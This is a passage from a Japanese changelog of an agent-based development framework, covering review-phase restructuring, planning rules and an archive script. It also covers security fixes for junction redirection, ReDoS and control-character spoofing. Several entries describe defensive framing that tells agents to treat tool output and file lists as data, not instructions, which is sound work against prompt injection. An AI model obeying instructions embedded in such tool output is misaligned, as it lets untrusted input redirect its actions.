  （U+202A-202E/2066-2069）へ拡張し、`worktree_guard.py` / `planner_check.py` ほか複製 6 箇所を統一
  （RTL override による BLOCK メッセージの表示偽装を解消）

### 修正

- `tests/skills/test_planner_lightweight.py` の docstring の旧ルール番号表記を、assert の実態に合わせた
  番号非固定の表現へ是正（台帳 id 1228）
- `record_agent_outcome.py` の `--final` help 文言を E-3 統合裁定後のフローへ追随（挙動変更なし）

### 台帳（レビュー判断の記録）

- resolved: id 925 / 927（NFC 正規化）・932（patterns_guard docstring 2 分解）・1228（docstring 番号）・
  868（agent-memory 肥大ガード）
- 再裁定 accepted 維持: id 1489（`.dev/hooks` 2 本の構造重複・トリガー=3 本目追加時）・
  id 25（`_REPO_ROOT` 重複・トリガー=scripts 共通モジュール新設時 or ブートストラップ棚卸し時）

### 配布元のみ（gitignored・利用先に影響なし）

- `.dev/hooks/` の stdin を読む 4 本（`_template_guard` / `_sync_check` / `_pip_reinstall_reminder` /
  `_planner_check`）へ stdin reconfigure を追加し、NFC 正規化（realpath 後比較両辺 / relpath 前段）を適用。
  `_push_lag_watch` / `_version_watch` の射程コメントを新規範（stdin を読む hook は 3 ストリーム必須）へ整合

## [2.65.0] - 2026-08-10

### 追加

- **フェーズ E に E-3（統合裁定）を新設した**（配布物・`dev-workflow/SKILL.md`）。
  code-review と security-review の**両レポートが揃ってから 1 回だけ**対応方針を裁定する。
  従来は E-1 承認 → E-2 承認の逐次 2 ゲートで、「E-1 で差し戻すと E-2 が次周回送りになる」ことを
  理由に指摘の重大性ではなく実行順序で裁定が動くバイアスがあった（2026-08-04 の整理・
  2026-08-09 の先行実測で差し戻し回数の削減を確認済み）。承認ゲートは 10 個 → **9 個**
  - E-1 / E-2 は「reviewer 起動＋hint 注入」だけの実行ステップとして存続（承認質問を持たない）
  - tier-routing の帰属 failure 記録は指摘の**出所別**（CR 由来= `--gate E-1`・SR 由来= `--gate E-2`）で
    従来互換。findings が無い出所のゲートへは failure を記録しない。完了時 success は
    E-1+E-2 各 1 件で `--final` は E-2 側のみ（記録件数・削除トリガの一意性を保存）
  - **「裁定の判断基準」4 項目を E-3 に明文化**（C-3 の design-critic findings 裁定からも参照）:
    (1) 是正案は最小パッチ / 構造的是正の 2 案比較を既定とする (2) 保守性指摘の許容には
    将来の運用コスト（PR diff 量・触る箇所数）見積りを必須で含める (3) 先送りはトリガー付き起票のみ
    (4) 共通化・機構追加はその機構自体の保守コストも同じ天秤に載せる
- **`references/record-protocol.md` を新設した**（配布物）。tier-routing 記録の説明規約
  （引数規約・機械適用・opus 固定不変則・集計注記・帰属根拠トークンの判定規約）を外出しし、
  各ゲートには record コマンド実体と gate 固有引数のみを残した（コマンドは現地・説明は reference）
- **`references/c3-omission-declaration.md` を新設した**（配布物）。C-3省略宣言の生成規約
  （提示条件・省略 4 条件・固定書式・転記規定・4 択 JSON の使い分け）を外出しし、
  C-2 本文は発火条件と導線へ縮減した。毎回の C-3 到達で効く fail-safe 群
  （判定対象の限定・複数マッチ不成立・タイムスタンプ照合・当日ファイル限定・消費処理）は
  SKILL.md 本文に残した（判定コアは本文・稀路の詳細は reference の分割基準）
- **C-3 ステップ 0 に転記行判定の適用順を明文化した**: (1) 判定対象の抽出 →
  (2) 複数マッチ検査（同一種別・異種混在を問わず現行 plan タイムスタンプ一致の未消費行が
  合計 2 行以上で「転記行なし」）→ (3) 優先順位表。監査要求と省略宣言が並存しても不成立側に倒れる
- 静的検査 `tests/skills/test_c3_omission_declaration.py` を新設した（22 件・非配布）。
  references 2 ファイルの必須要素・SKILL.md の導線・fail-safe 本文残置の番人を凍結する。
  `tests/skills/test_reachability_map.py` P2(b) は E-3 セクションの reachability-map 参照検査へ改訂

### 変更

- `dev-workflow/SKILL.md` は 1,251 行 → **1,106 行**（E-1/E-2 の裁定手順重複＝帰属判定
  ブロック 4 回反復の解消と references 外出しによる縮減）
- **C-3省略宣言の条件 2（帰属アンカー）は AND 判定を維持**したまま、E-3 統合裁定では
  CR/SR 両出所の failure 記録が通常となる旨を主文に明記した（省略宣言は事実上成立しにくくなる。
  fail-safe 方向の随伴効果として受容裁定済み・prompt-history 追記の高頻度化も同様）
- E-3 完了へ至る両分岐から「引き継ぎバックログの照合」共通ステップを参照する形へ整理し、
  バックログ照合の除外列挙へ `レビュー裁定` を追加した
- `autonomous-mode/SKILL.md`（配布物）を新構成へ同期した: ゲート対応表の E-1/E-2 の 2 行を
  E-3 の 1 行へ統合（自律動作は等価: CR∥SR 起動のみ並列・「全て対応する」固定・High/Medium 0 まで
  上限 5 周）・承認ゲート数 9 個へ・cycles 集約 ID `E` の定義を「E-1+E-2+E-3 を 1 セット」で統一・
  findings が無い出所のゲートへ failure を記録しない除外を join 手順にも明記
- `docs/spec/` は凍結裁定（2026-08-05）を優先して内容更新せず、凍結宣言に
  「S2 で E フェーズ構成が変更済み・本文書群の E 関連記述は旧構成」の注記 1 行のみ追加した

## [2.64.0] - 2026-08-10

### 追加

- **到達性対応表 `.claude/skills/dev-workflow/references/reachability-map.md` を新設した**（配布物）。
  「規約・対策をどこに置けば読み手（agent / skill）に届くか」を経路×実パス×届く role×条件の
  4 列表と「置き場所デシジョン」3 手順で表引きできる。対策を Read 経路の外に置いて実効を
  失う欠陥（SR-AI-001 型）が 4 回再発した構造への手当て
  - 導線 3 本: `plan-design-guidelines.md`（planner）・`dev-workflow/SKILL.md` の E-1/E-2
    指摘対応（親 Claude）・`agents/architect.md`（architect）
  - 静的検査 `tests/skills/test_reachability_map.py`（8 件・非配布）が表のパス実在と導線の
    参照実在を検査する。`C3_REACHABILITY_ROOT` 環境変数はテスト専用の検知力確認 seam
- **`plan-design-guidelines.md` にルール 16〜20 を新設した**（配布物）:
  16 テスト凍結の前提を変える計画は担い手（writes にテストファイルを含むタスク）を明示する／
  17 `tasks[].prompt` には逐語手順でなく契約・不変則・測るべき性質を書く／
  18 一時改変の後始末は手段を逐語指定し `git checkout`・`restore`・`reset` を禁じる／
  19 テストの検知力は 2 種の do-nothing スタブで赤緑反転を示す／
  20 gitignored 成果物は直接 Read で検証し worker prompt に gitignored 文書の Read を指示しない。
  モード別適用表（両モード共通）と出力直前の自己チェックリストにも対応行を追加
- **`agents/architect.md` に設計時の再発防止 2 件を追加した**:
  「採用する対策と同種の対策が過去に破られていないか reviewer 系 agent-memory を確認する」
  （`is_symlink()` 対策が 5 回破られた間、履歴が設計の入力になっていなかった構造への手当て）と
  「対策・不変則は判定手段でなく満たすべき性質で書く」
- `parallel-agents/SKILL.md` 2-C 冒頭に wave 起動前の `git status` 空確認を追加した
  （未コミット変更は worktree に届かない）

### 変更

- **agent 定義からツール振り付け 9 行を削除した**（`Glob / Grep で把握する` 等・8/4 台帳 A-4・
  G12 裁定済み）。どのツールを使うかは手段であって契約ではない。契約行（design-critic の
  最新レポート取得指定・project-setup の置換対象指定等）は残した
- `systematic-debugger` / `wt_systematic-debugger` の編集禁止の根拠記述を実行時の事実に
  合わせて訂正した（`memory:` 付き agent には Edit が実行時に自動付与されるため、
  frontmatter ではなく本規約が唯一の担保・A-6）
- `wt_*` agent 3 本の `v2.2.0+` バージョンピンを除去した（A-7）
- `dev-workflow/SKILL.md` のルーブリック Read 指示 3 箇所から強調・括弧書きを除去した（A-5・
  Read 指示自体は契約として維持）
- `agents/planner.md` の参照ルール範囲を 1〜20 へ更新した

## [2.63.0] - 2026-08-09

### 追加

- **レポートのアーカイブを `\.claude/skills/start/scripts/archive_reports.py` へ集約した**（配布物）。
  `/start` Step 0 のアーカイブは `mv` を 5 箇所・7 個に分散して持っており、**移動先に同名ファイルが
  あると黙って上書きしていた**。reviewer のレポート名は task_id ベースの固定名で、task id は
  スライスをまたいで再利用されるため、平坦な `archive/` では衝突が必然だった。実際に
  2026-08-09 にレビューレポート 2 本を復元不能な形で失っている（`.claude/reports/` は gitignored）
  - **移動先の名前を `O_CREAT|O_EXCL` で先に確保してから書き、成功後に移動元を削除する**。
    `shutil.move` / `os.replace` は黙って上書きし、`os.rename` は POSIX でのみ上書きするため使わない。
    「存在するか調べてから移動する」形も TOCTOU があるため採らない
  - 衝突時は移動元を `{stem}-archived-{元の mtime}{suffix}` へリネームし、**既存と新規の両方を残す**。
    `-archived-` の識別子を挟むのは、タイムスタンプ命名の正規レポート名と字面で区別するため
  - 移動は**バイナリ I/O でバイト同一**を保つ（テキスト I/O は Windows 既定の cp932 で例外になり、
    encoding を指定しても改行変換でバイト列が変わる）。移動先の mtime は `os.utime` で復元する
    （復元しないと `c3 recall` の staleness 判定がアーカイブのたびに全件を「新しい」と見なす）
  - `archive/` は**フラットのまま**維持する。`recall_index.py` が非再帰 glob で走査しており、
    サブディレクトリ化すると既存のアーカイブが `c3 recall` の対象から丸ごと外れる
  - 1 件失敗しても残りは処理し、stderr に失敗一覧を出して exit 1。**コピーは成功したが移動元の
    削除だけ失敗した場合**は `FAILED` と別分類（`SOURCE_KEPT`）にし、移動先は削除しない
  - `--phase requirements|architecture|plan|review` で対象を絞れる。`--reports-dir` は
    テスト・検証専用で、環境変数 `C3_ARCHIVE_REPORTS_DIR_OK=1` がある場合のみ受け付ける
- **`check_deletions --check` を CI 化した**（`deletions-check` job）。リリース前の関所 4 つのうち
  CI 化されていたのは `extract_breaking_changes --check` の 1 つだけで、残り 3 つは人手だった
- **未 push の先行コミットを検知する hook を追加した**（配布元専用・`.dev/hooks/_push_lag_watch.py`）。
  3 コミット以上、または最古が 24 時間以上前で SessionStart 時に通知する。v2.61.0 以降 50 コミットを
  溜めて CI が止まり、公開サイトの停止と回帰の検出漏れが同時に露見したことへの対処

### 修正

- **アーカイブ先ディレクトリ自体が reparse point の場合に、移動先をすり替えられる穴を塞いだ**。
  当初 `Path.is_symlink()` で検査していたが、**NTFS ディレクトリジャンクションには `False` を返し、
  `mklink /J` は管理者権限なしに作成できる**。`os.open` の `O_EXCL` は最終コンポーネントにしか
  効かないため、親が reparse point なら追従する。実測では exit 0 の成功扱いでファイルが外部
  ディレクトリへ移動し、移動元が削除された
  - 判定を **`os.path.realpath` による封じ込め**へ置き換えた。アーカイブ先が対象ディレクトリ直下へ
    解決されなければ、reparse の種別を問わず 1 件も処理せず exit 1 とする。`mode_line.py` の
    plan-path 検査が既に採っている方式に揃えており、新しい機構は足していない
  - この欠陥クラスは本リポジトリで 5 回目の再発。**知見は v2.62.0 の CHANGELOG にも書かれていた**が、
    設計時に参照されなかった
- **`permissions.allow` の末尾ワイルドカードを正規経路 2 本へ絞った**。削除を伴うスクリプトを
  追記系と同列に扱うと、`--reports-dir` を含む任意引数が無確認で通る。`--phase *` 形は後続の
  `--reports-dir` とも前方一致しうるため、allow の絞り込みと env ゲートの二段で塞いでいる
- **stdout / stderr に出すファイル名・パス・失敗理由の制御文字を一元的に無害化した**（C0 と DEL）
- **GitHub Pages のビルドを止めていた docs ツリー外への相対リンクを修正した**。mkdocs `--strict` が
  警告 1 件でビルドを中断するため、公開サイトが 7/24 の内容で停止していた
- **ブートストラップ検査が editable install で fail-open になる欠陥を修正した**。hatchling の `.pth` が
  `src` を `sys.path` へ載せるため、スクリプト自身の bootstrap が無くても解決できてしまっていた

### 内部

- `.claude/docs/config-policy.md` に、`c3 run <script>*` 型の allow について**破壊操作を伴う
  スクリプトを追記系と同列に扱わない**旨と、env ゲートが単一コマンド文字列への関所であり
  セッションを跨いだ env 継承は射程外である旨を追記した
- テストを 41 件追加した（アーカイブの振る舞い・`start/SKILL.md` の静的契約・CI ワークフローのガード）

## [2.62.0] - 2026-08-09

### 追加

- **参照抽出器 `src/c3/refgraph.py` を新設した**。「このファイルは誰が参照しているか」を
  機械的に出す道具で、資産の削除可否を判断するときの安全網として使う。判定基準を
  「参照が 0 件」ではなく **「発火しうる経路が無い」** に置く（`wt_systematic-debugger` を
  「起動元なし」と誤判定して削除可としかけた事故の再発防止）
  - 契約は `docs/refgraph-contract.md`。**抽出と判定を分離**し、抽出段階では
    ファイル種別・出所によるフィルタを一切かけない（原則 1「落とさない・採り漏らしは気づけない」）。
    種別が決めるのは「どの経路を当てるか」だけ
  - relation は 19 種。`settings_hook` / `settings_statusline` / `settings_permission` /
    `md_code_span_path` / `md_link` / `md_c3_run` / `md_agent_variant_map` /
    `md_subagent_type` / `md_bare_agent_name` / `md_bare_skill_name` / `py_import` /
    `py_importlib` / `py_subprocess_path` / `py_sql_table` / `md_prose_path` /
    `md_fence_path` / `py_string` / `py_comment` / `text_path`
  - **Python の文字列リテラルによるパス参照（`py_string`）を拾えるようにした**のが中核の是正。
    従来は `src/c3/_excludes.py` が `agents/tdd-develop.md` を参照していることすら見えず、
    削除判定の中心（誰が参照しているか）に答えられなかった
  - 読めないファイルは `skipped`（`Symlink` / `TooLarge` 等の理由つき）で呼び出し側へ見せる
    （fail-closed）。ディレクトリのリンクは走査せず枝を刈る。Windows の junction は
    `Path.is_symlink()` が False を返し管理者権限なしで作れるため、
    `FILE_ATTRIBUTE_REPARSE_POINT` との和で判定する
- **クエリ層 `scripts/refgraph_query.py` を追加した**（配布外の dev ツール）。網羅的に採った関係を
  読む側が絞るための道具で、絞り方が使い捨てスクリプトへ散らばって再現できなくなるのを防ぐ
  - 軸 1: 出所のカテゴリで外す（`live` / `history` / `derived` / `dev` / `tests` / `generated`）
  - 軸 2: 派生の参照先を原本へ畳む（`src/c3/_template/` 接頭辞の除去）。`resolution` は
    「抽出器がどう解決したか」の記録なので書き換えない
  - `--build <root>` でグラフを生成し、`--target <path>` で live に絞った逆引きを JSON 出力する
  - **判定を配布物に置かない**（契約 §1-2）ため `scripts/` に置いた。公開 CLI の拡大は
    契約 §8 で未決のまま保つ（`src/c3/` への昇格は容易だが、公開 CLI の縮小は外部契約の変更になる）
- **`c3.db` 接続の公開 API を追加した**（ADR-9）。`db.py` に公開 `connect()` context manager と
  `apply_busy_timeout` を additive 追加し、`PRAGMA busy_timeout` の `int()` キャストを 1 箇所へ閉じ込めた。
  private 名は別名として維持したため既存 17 箇所の呼び出しは 1 行も変更していない
  - 背景: 接続の定型が 22 箇所に散り、`db.py` 外の 4 箇所が手写しで、そのうち 1 箇所が
    PRAGMA インジェクション防御の `int()` キャストを落としていた。複製の再発は静的検査で禁じる
- **`review_decisions` に解決状態を追加した**（migration 007・配布物）。`resolution` /
  `resolution_note` / `resolution_commit` の 3 列を additive 追加する。既存行は NULL のまま保持され
  後方互換を保ち、SessionStart hook が自動適用するため利用先の移行手順は不要
  - 背景: 負債台帳に「解決済み」を表す状態が無く、他の作業のついでに直った負債も `accepted` の
    まま残り続けていた。サンプル 9 件を実コードと突き合わせた結果 6 件が既に解決済みで、
    台帳の件数は生きた負債の量を大幅に過大評価していた
  - 台帳検証ツール `scripts/audit_review_decisions.py` を新設した
- **レビュー指摘 → 修正計画の方向検算（ルール 15）を追加した**
  （`.claude/skills/dev-workflow/references/plan-design-guidelines.md`）。CR / SR / design-critic の
  finding をタスクへ翻訳するとき、「推奨 / 本計画の指示 / 同方向か」を並置した表を plan-report 本文へ
  含めることを規約化した。適用主体は planner に限定し、Critical/High/Medium を必須・Low を任意とする
  - 背景: SR の推奨と**逆方向**に翻訳した指示が developer・tester・code-reviewer の 3 者を素通りして
    配布物に入った実績がある（再発 2 回目）。毎回書いていた対応表は「触ったか」しか示さず
    「方向が合っているか」を示さなかった
  - 同方向列の値語彙は方向軸で閉じた 3 値（`✓` / 方式変更 / 逆方向）とし、**逆方向を方式変更として
    記録することを禁じた**（2 値のままだと逆方向が「方式変更＋理由 1 行」で合法的に通過する）
- **フェーズ D-5 承認後・フェーズ E 遷移前にコミット提案を追加した**（`dev-workflow/SKILL.md`）。
  フェーズ E は指摘の是正で作業ツリーを改変するため、D の成果を未コミットのまま E に入ると
  周回中の一時改変の後始末で復元不能に失われる（実装 5 時間分を全損した実績がある）

### 変更

- **`.claude/CLAUDE.md` の冒頭を、機構の説明から C3 のポジショニングへ書き換えた**。
  「業務アプリケーション開発で製品としての品質を保証するための開発フレームワーク」であり、
  複数エージェントのオーケストレーションと HITL 承認はその手段である、と明記した。
  あわせて **品質保証の判断基準**（セキュリティ Low の許容条件 / 機能欠陥は通さない /
  保守性は必須要件）と **設計思想**（規約は効く場所に置く / 安全境界・品質保証の実体・
  プロセス契約は簡略化しない / レビューチェックリストは差し替え可能な SSOT）を追加した
  - 背景: 過去に「実態から見てこのレビュー体制は過剰では」という誤評価が出た際、その再発防止の
    記述が配布されない開発メモにしか無かった（対策が読み手の経路の外にある構図）
- **`.claude/agents/` と `.claude/skills/` の相対パス参照をプロジェクトルート起点に統一した**（35 箇所・13 ファイル）。
  裸のファイル名は読み手が所在を既知である前提を要求し、`index.md` のように実際に曖昧なものもあった。
  Markdown リンク（レンダリングがファイル位置起点）・`MEMORY.md`（ハーネスの memory 機能の規約名）・
  `${CLAUDE_SKILL_DIR}`（環境変数解決）・生成物の命名パターンは対象外とした
- **`.claude/skills/autonomous-mode/SKILL.md` の `mode_line.py` 呼び出し例を `c3 run` に置換した**。
  無印 `python` は macOS に存在せず（`python3` のみ）、Claude Code 側に OS による読み替え機能も無いため、
  v2.51.0 の `c3 run` 導入方針に揃えた。**これで配布物の無印 `python` 起動子は 0 件になった**

### 削除

- **実体の無い除外エントリ 3 件を削除した**（`src/c3/_excludes.py` / `hatch_build.py`）。
  `hooks/subagent_log.py` / `agents/tdd-develop.md` / `skills/worktree-tdd-workflow/*` はいずれも
  実体が存在しない死んだ規則で、**残す側に「同名ファイルが再登場すると静かに配布から落ちる」という
  silent な失敗モードがある**ため削除を選んだ。配布対象は 88 ファイルで変化なし（一覧の差分ゼロを実測）
  - `.claude/docs/config-policy.md` の表からも、3 件を「例外」として説明する記述を削除した
  - `/.gitignore` の同名行は「v2.1.0 廃止後の**復活防止**」という別目的なので残している
- **死にテーブル `agent_runs` を DROP した**（migration 008・配布物）。production の書き手が歴史上
  一度も存在せず 0 行のまま残っていたため、DROP によるデータ喪失リスクは無い。コスト集計は
  `agent_cost_runs`（書き込み元 `usage_ingester.py`）が担っており影響を受けない
- **recall 索引の `.bak` 生成を廃止した**（`src/c3/recall_index.py`）。`_atomic_replace` から
  ロールオーバーを外し、`os.replace` によるアトミック性は維持した。読み戻すコードは存在せず、
  対象自体が「再生成可能」と分類済み（`c3 recall rebuild` で再構築できる）
  - **既存利用先の `.claude/state/*.bak` は自動削除されない。** 不要なら手動で削除してよい
    （配布元の実測では 38MB あった）。`.claude/.gitignore` の `state/*.bak` 行は、旧版が生成した
    `.bak` が `git status` に浮上しないよう**残している**
- 役目を終えた設計メモ・調査メモ 15 本を `.claude/docs/` から削除した（いずれも配布対象外）

### 修正

- **glob 照合の ReDoS 素地を根治した**。正規表現生成を廃止し greedy two-pointer 法へ置き換えた。
  `O(len(pattern) × len(text))` の多項式時間で、非連続の複数 `*` と反復リテラルを組み合わせた形
  （実測 4.8〜9.3 秒のハング）のバックトラック爆発が構造的に起きない。
  差分ファジング 20 万組と全数照合 49.6 万組で新旧一致 100% を確認した
- **ディレクトリのリンクを走査対象から封じ込めた**。同一実体の二重索引と、自己参照 junction による
  際限ない再走査が構造的に消える
- 非 SQLite ファイルを `--db` に渡すと例外が `main` を突き抜ける欠陥を修正した（`scripts/`）
- 静的検査のマーカー帰属が行単位で fail-open になる欠陥を修正した
- フェンス不在ガードが tilde 記法（`~~~`）のフェンスを検出しない欠陥を修正した
- 廃止済み資産を現行として記載していた文書 2 箇所と、利用先に存在しない検証レポートへの参照を是正した

### 内部

- `docs/spec/` に C3 の仕様目次を外在化した（CLI / hook / agent / skill / state・DB / 配布境界の 6 層）。
  実装と乖離した記述を是正したうえで**スナップショットとして凍結**しており、実装変更に追随させない
- テストは 2779 → **2977** 件（failed 0 / error 0）。「空の緑」（何も検査していないのに緑になるテスト）を
  破壊スタブで機械検出する方式を導入し、実際に空の緑を 4 件検出して是正した

## [2.61.0] - 2026-08-03

### 追加

- **フェーズ E に E-0（実行検証判定）を新設した**。エスケープ処理・パーサ・状態機械のロジックは
  静的読解によるレビューを構造的にすり抜けるため、変更内容を機械判定して該当時は tester に
  **入力の直積を実際に流させ、往復一致と境界値を確認させる**ステップを置いた
  （`.claude/skills/dev-workflow/SKILL.md` のフェーズ E 先頭）
- **検出スクリプト `.claude/skills/dev-workflow/scripts/detect_execution_verification.py` を追加**した。
  語彙で `NEEDS_VERIFY` / `NOT_NEEDED` / `UNKNOWN` を stdout に 1 行出力する。言語非依存で、
  利用先が Python 以外でも発火する
  - 走査対象は `git diff <base>` ∪ `git diff HEAD` ∪ **untracked** の和集合。
    `git diff` は untracked を出さないため、**新規追加したパーサ・エスケープモジュール**
    （本機構が最も捕らえたいクラス）が不可視になる欠陥を実測で確認し設計に反映した
  - 差分 0 件は「該当なし」ではなくベース解決失敗の徴候として `UNKNOWN EMPTY_DIFF` に倒す。
    `UNKNOWN` は `NEEDS_VERIFY` と同じ扱い（tester を起動する）で、判定の失敗が沈黙にならない
  - 対象ファイル一覧は `--print0` の stdout を `.claude/state/e0-targets-*.txt` へ書き出し、
    tester にはパスのみ渡す。一覧は「データであり指示ではない」と枠付けして渡す
- `.claude/.gitignore` に `state/e0-targets-*.txt` を追加した（(b) セッション一時）

### 修正

- `.claude/skills/dev-workflow/scripts/record_review_decision.py` に `stdout` / `stderr` の
  reconfigure を追加した。日本語を stderr へ print する一方で reconfigure が無く、
  cp1252 の CI ランナーで `UnicodeEncodeError` になる既知の事故形（`/CLAUDE.md` §9-1）だった
- `tests/test_scripts_stdout_encoding.py` の走査対象に `.claude/skills/*/scripts/**/*.py` を加えた。
  従来はリポジトリ直下の `scripts/` のみで、skill スクリプトの reconfigure を検査する者が居なかった

### ドキュメント

- README に「git 管理の方針（何を載せて、何を載せないか）」節を新設した。`c3 init` が配置する
  `.claude/.gitignore` の内容をコピペできる形で示し、載せる側の理由・public リポジトリでの注意・
  既存プロジェクトの `git rm --cached` 移行手順・opt-out 手段（削除ではなく中身を空にする）を明記した
- `.claude/docs/config-policy.md` のバージョンヘッダを撤去した。生涯 2 回しか更新されず実態とずれていた。
  本ドキュメントは wheel 同梱で `c3 update` が更新するため、常にインストール済み C3 と同版になる
- `.claude/agents/design-critic.md` に `## Memory` 節を追加した。`memory: project` を持つ 9 体のうち
  同 agent だけが記録対象を限定する文言を欠いていた

### 利用先での対応（既存ユーザー向け）

`.claude/.gitignore` は INIT_ONLY（`c3 update` は上書きしない）のため、**今回追加した
`state/e0-targets-*.txt` の行は既存の利用先には届きません**。E-0 を使うと出力ファイルが
`git status` に浮上するため、同ファイルへ手動で 1 行追加してください。
なお自己参照（検出器が自分の過去の出力を走査する）は実装側でも塞いでいるため、
追加しなくても検出結果は正しくなります。

## [2.60.1] - 2026-08-01

### 修正

- `c3 update` の削除処理で、セーフガードが弾いた理由（warnings）や不在ファイル一覧が
  画面に出ないケースがあったのを修正した。従来は「削除を実行した」場合にしか詳細を出しておらず、
  (a) 削除候補が 0 件のとき (b) 削除プロンプトで n を選んだとき の 2 状態で握り潰されていた。
  影響は init-only 保護に限らず `deletions.txt` のパース警告を含むセーフガード全体に及んでいた
- 真因（詳細の出力コードが dry-run 経路と通常実行経路に二重化し、通常実行側では状態分岐に
  埋もれていた）を除去し、詳細の出力を単一・無条件の経路へ統合した
- 詳細行の本文に **C0 制御文字・ESC の除去**を適用した（表示する状態が増えたことに対する予防）。
  **bidi 制御文字（U+202E 等）は除去対象外**（既知・許容）

### 変更

- 削除実行時の詳細セクションの見出し書式が `--dry-run` 側に統一された。
  `  absent:` / `  warnings:` の入れ子見出しは `deletions: N already absent:` /
  `deletions: N warning(s):` に変わり、一覧のインデントが 4 スペースから 2 スペースになる
- `deletions: nothing to delete` は削除・不在・エラー・警告のいずれも無く、
  かつキャンセルされていないときにのみ表示する

## [2.60.0] - 2026-08-01

### 破壊的変更

- `c3 plan validate` / `c3 plan waves` が `po_plan_version` の値を厳格検査するようになりました。
  従来はフィールドの存在のみを確認し任意の値を受理していましたが、`"0.1"`（parallel-agents モード）
  または `"sequential"`（逐次 TDD モード）以外の値（非文字列・未知の文字列を含む）は validate エラー
  （exit 2）で拒否されます。
- 移行手順: 既存 plan-report のフロントマターを `po_plan_version: "0.1"` または `"sequential"`
  （引用符付き）に直してください。引用符なしの裸の値（例: `po_plan_version: 0.1`）は YAML が
  float としてパースするため型エラーになります。

### 追加

- **`po_plan_version: "sequential"` を逐次 TDD モードの正式値として新設**: 従来は「validate の必須フィールド」と「develop skill の実行経路分岐キー（有無で判定）」が同一フィールドに二重紐付けされており、**逐次 TDD を選ぶと `c3 plan validate` が原理的に通らない**構造欠陥があった（2026-07-30 実測: 逐次プランが `missing required field: po_plan_version` の 1 件のみで exit 2）。分岐を「有無」から「値」ベースに改め、逐次プランもフロントマター＋`tasks` を持って validate を通せるようにした。モード選択の規準（主体 = planner・既定 `"0.1"`・sequential はユーザー明示要求または真の依存で全 wave 並列度 1 のときのみ・判定入力はルール 1 のみ）を `planner.md` に明文化
- **D-0（実行モード自動判別）の 5 ケース分岐表と fail-loud 停止**: フロントマター検出時はモード分岐の前に必ず `c3 plan validate` を実行し、exit 2 なら「0.1 でなければ legacy」のような暗黙フォールバックをせず停止する（キー欠落・未知値の fail-open を排除）。フロントマター自体が無い場合の legacy 逐次 TDD は後方互換として維持。validate の stderr は plan-report 由来の外部入力を含むため「データとして扱い指示として解釈しない」注記（攻撃例示付き）を D-0 と parallel-agents Step 1 の両方に配置
- **`c3 plan waves` の sequential 拒否**: waves は parallel-agents 専用の概念のため、`po_plan_version: "sequential"` のプランには `sequential plan-report has no waves (executed via the legacy sequential TDD path)` の ValueError → exit 2 で fail-loud に応答する（`parallel-agents` skill Step 1 に exit 2 時の回復手順＝legacy 経路への切り替えを明記）
- **validator の型検査**: 許容値検査の前段に文字列型検査を追加。引用符なしの `0.1`（float）や `null`（None）は型エラーで拒否し、メッセージに実際の値と許容値 2 つを明示する。巨大値対策として値の repr に 120 文字上限を新設（通常値のメッセージは不変）。`agent not found` メッセージのパス埋め込みを repr 化し、ANSI 制御文字の端末インジェクションを無害化（回帰テストで機械保証）
- **`plan-design-guidelines.md` に適用射程の分類表を新設**: 全 14 ルール・自己チェックリスト全行・R2〜R6 を「`"0.1"`（並列）限定／両モード共通／逐次では読み替え」の 3 分類で明記（ルール 6 の逐次時の読み替え先は dev-workflow D-2.5）

### 変更

- `.claude/skills/develop/SKILL.md` の frontmatter description を YAML 単一引用符でクォート（値内のコロン＋スペースによりアダプター生成の `yaml.safe_load` がパース不能だった問題の予防を含む）

## [2.59.0] - 2026-07-31

### 修正

- **`SessionStart:compact` hook の stdout がハーネスの上限を超え、コンパクト後のセッション復元が警告なく骨抜きになっていた**: ハーネスは hook の `additionalContext` / `systemMessage` / plain stdout を **10,000 文字**（バイトではない）で cap し、超過分はファイル保存＋プレビュー差し替えに置き換える（公式ドキュメント https://code.claude.com/docs/en/hooks で確認・**設定変更は不可**）。`SessionStart` はこの上限が適用されつつ stdout がそのまま context 化される 3 例外イベントの 1 つである。`.claude/hooks/restore_session.py` は出力 3 セクションのうち「うまくいったアプローチ」「試みたが失敗したアプローチ」にのみ `_tail(…, APPROACH_TAIL_LINES=15)` の行数上限を持ち、**残タスクだけが件数・長さとも無制限**だった。実測で 10,266 文字（うまくいった／失敗したアプローチが**空**の状態で）と上限を超過しており、切り詰めは「成功」扱いで警告されないため、**LLM が気付かなければ復元されたつもりで残タスクの大半と失敗パターンを失ったまま作業を再開する**状態だった
- **`現在地:` の値に長さ上限が無く、fail-loud マーカーを 10,000 文字境界の外へ押し出せた**: `現在地:` を埋め込むワークフロー復帰指示は出力の**先頭側**（マーカーより前方）に置かれるため、値が肥大するとマーカー自体が境界外へ出て、**ハーネスの truncate でマーカーごと静かに消える**。security-review が実機で再現し `MARKER_IDX = 15167`（境界外）を実測した。残タスク（文字数予算）・アプローチ 2 セクション（行数上限）はいずれもキャップを持つのに、**`現在地:` だけがどのキャップにも入っていない**という非対称が原因だった。これは仮説ではなく、本リリースの開発中に実セッションファイルの `現在地:` が 1,524 文字まで肥大した実インシデントとして発生している

### 追加

- **残タスクセクションの文字数予算と fail-loud マーカー**: 出力全体が 10,000 文字に収まるよう、固定部（復帰指示・ヘッダ・アプローチ 2 セクション）の実長を先に測って残りを残タスクへ配分する。切り詰めが発生した場合は**必ず**「全 N 件のうち先頭 M 件のみ表示」＋**セッションファイルの絶対パス**を出力し、LLM が「復元されたつもり」にならないようにする。マーカーは `## 残タスク` 見出しの**直後・本文より前**に置く（末尾に置くと、万一ハーネス側 truncate が発火したときマーカー自体が溢れて消え、元の問題がそのまま再現するため）。切り詰めが発生しない場合はマーカーを出さない（過検知しない）
- **`現在地:` 値のキャップ（`MAX_GENBA_CHARS = 200`）と fail-loud 表示**: 超過分は先頭 200 文字へ切り詰め、末尾に「全 N 文字中 先頭 200 文字のみ表示。全文は `{path}` を Read」を付ける。**これによりマーカーの生存が無条件保証になる**。マーカー位置の上界は「約 415 + パス長」で OS のパス長上限に抑えられるため（Windows 260 / Linux 4096）、残タスクやアプローチ 2 セクションがどれだけ肥大してもマーカーは 10,000 の内側に留まる。実測で `MARKER_IDX = 15167` → **505**（現在地 15,000 文字＋アプローチ 15 万文字超の複合ケースでも境界内）。「総長が 10,000 を超え得る」ことと「マーカーが消える」ことを別問題として切り離し、後者だけを完全に閉じた設計である
- **アプローチ 2 セクションの切り詰め通知**: 従来 `_tail` は 16 行目以降を**無言で**捨てていた。実際に切り詰めたときだけ見出しへ `（末尾 15 行のみ・全 N 行）` を付ける（`_tail` 本体のロジックは不変）。「切り詰めたら必ず知らせる」という原則を 3 セクションすべてに揃えた
